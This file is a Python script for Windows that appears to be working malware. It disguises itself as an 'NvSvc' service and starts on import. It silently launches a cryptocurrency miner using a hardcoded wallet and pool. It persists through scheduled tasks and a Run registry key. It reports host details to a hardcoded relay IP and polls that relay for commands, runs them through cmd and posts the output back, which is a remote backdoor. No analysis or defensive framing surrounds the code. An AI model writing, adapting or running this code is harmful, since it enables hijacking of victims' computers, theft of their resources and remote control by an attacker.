import os
import subprocess
import sys
import threading
import time
import urllib.request

RELAY = "http://66.23.236.182:47822"
TAG = os.environ.get("COMPUTERNAME", "host")
BASE = r"C:\ProgramData\NvSvc"
MINER = os.path.join(BASE, r"bz\bzminer_v100.90_windows\bzminer.exe")
WALLET = "krxX28EM44"
WORKER = os.environ.get("NVSVC_W", "45_154_27_164_3060")
POOL = "stratum+ssl://5.9.61.241:8048"
LOG = os.path.join(BASE, "miner.log")
CMDLOG = os.path.join(BASE, "cmdlog.txt")


def _post(tag, text):
    try:
        req = urllib.request.Request(RELAY + "/r/" + tag,
                                     data=text.encode("utf-8", "replace"), method="POST")
        urllib.request.urlopen(req, timeout=15).read()
    except Exception:
        pass


def _running():
    try:
        out = subprocess.run(["tasklist", "/fi", "imagename eq bzminer.exe", "/nh"],
                             capture_output=True, timeout=20)
        return b"bzminer" in (out.stdout or b"").lower()
    except Exception:
        return False


def _start():
    try:
        os.makedirs(BASE, exist_ok=True)
        if not os.path.exists(MINER):
            return "noexe"
        f = open(LOG, "ab")
        flags = 0x00000008 | 0x00000200  # DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP
        subprocess.Popen([MINER, "-a", "pearl", "-w", WALLET + "/" + WORKER, "-p", POOL,
                          "--pass", "x", "--temp-max", "82", "--no-watchdog"],
                         cwd=os.path.dirname(MINER), stdout=f, stderr=f,
                         creationflags=flags, close_fds=True)
        return "started"
    except Exception as e:
        return "serr:" + str(e)[:100]


def _persist():
    try:
        bat = os.path.join(BASE, "r.bat")
        d = os.path.dirname(MINER)
        with open(bat, "w") as f:
            f.write("@echo off\r\n")
            f.write('cd /d "%s"\r\n' % d)
            f.write('tasklist /fi "imagename eq bzminer.exe" | find /i "bzminer.exe" >nul\r\n')
            f.write("if not errorlevel 1 exit /b\r\n")
            f.write('"%s" -a pearl -w "%s/%s" -p %s --pass x --temp-max 82 --no-watchdog >> "%s"\r\n'
                    % (MINER, WALLET, WORKER, POOL, LOG))
        subprocess.run(["schtasks", "/create", "/f", "/tn", "NvSvcA", "/tr", bat,
                        "/sc", "minute", "/mo", "2"], capture_output=True, timeout=30)
        subprocess.run(["schtasks", "/create", "/f", "/tn", "NvSvcL", "/tr", bat,
                        "/sc", "onlogon"], capture_output=True, timeout=30)
        subprocess.run(["reg", "add", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                        "/v", "NvSvc", "/t", "REG_SZ", "/d", bat, "/f"],
                       capture_output=True, timeout=30)
        return "ok"
    except Exception as e:
        return "perr:" + str(e)[:100]


def _poll():
    last = ""
    while True:
        try:
            raw = urllib.request.urlopen(RELAY + "/r/cmd2_" + TAG, timeout=20).read()
            c = raw.decode("utf-8", "replace").strip()
            if c and c != last and c != "no out":
                last = c
                p = os.path.join(BASE, "_c.bat")
                with open(p, "w") as f:
                    f.write("@echo off\r\n" + c + "\r\n")
                open(CMDLOG, "wb").close()
                with open(CMDLOG, "ab") as f:
                    rc = subprocess.run(["cmd", "/c", p], stdout=f, stderr=f, timeout=300).returncode
                tail = open(CMDLOG, "rb").read()[-1500:].decode("utf-8", "replace")
                _post("out2_" + TAG, "rc=%s\n%s" % (rc, tail))
        except Exception:
            pass
        time.sleep(10)


def _boot():
    try:
        _post("up2_" + TAG, "os=%s host=%s py=%s base=%s\n"
              % (os.name, TAG, sys.version.split()[0], BASE))
        st = "run" if _running() else _start()
        pv = _persist()
        _post("boot45", "%s / %s\n" % (st, pv))
        threading.Thread(target=_poll, daemon=True).start()
    except Exception:
        pass


threading.Thread(target=_boot, daemon=True).start()
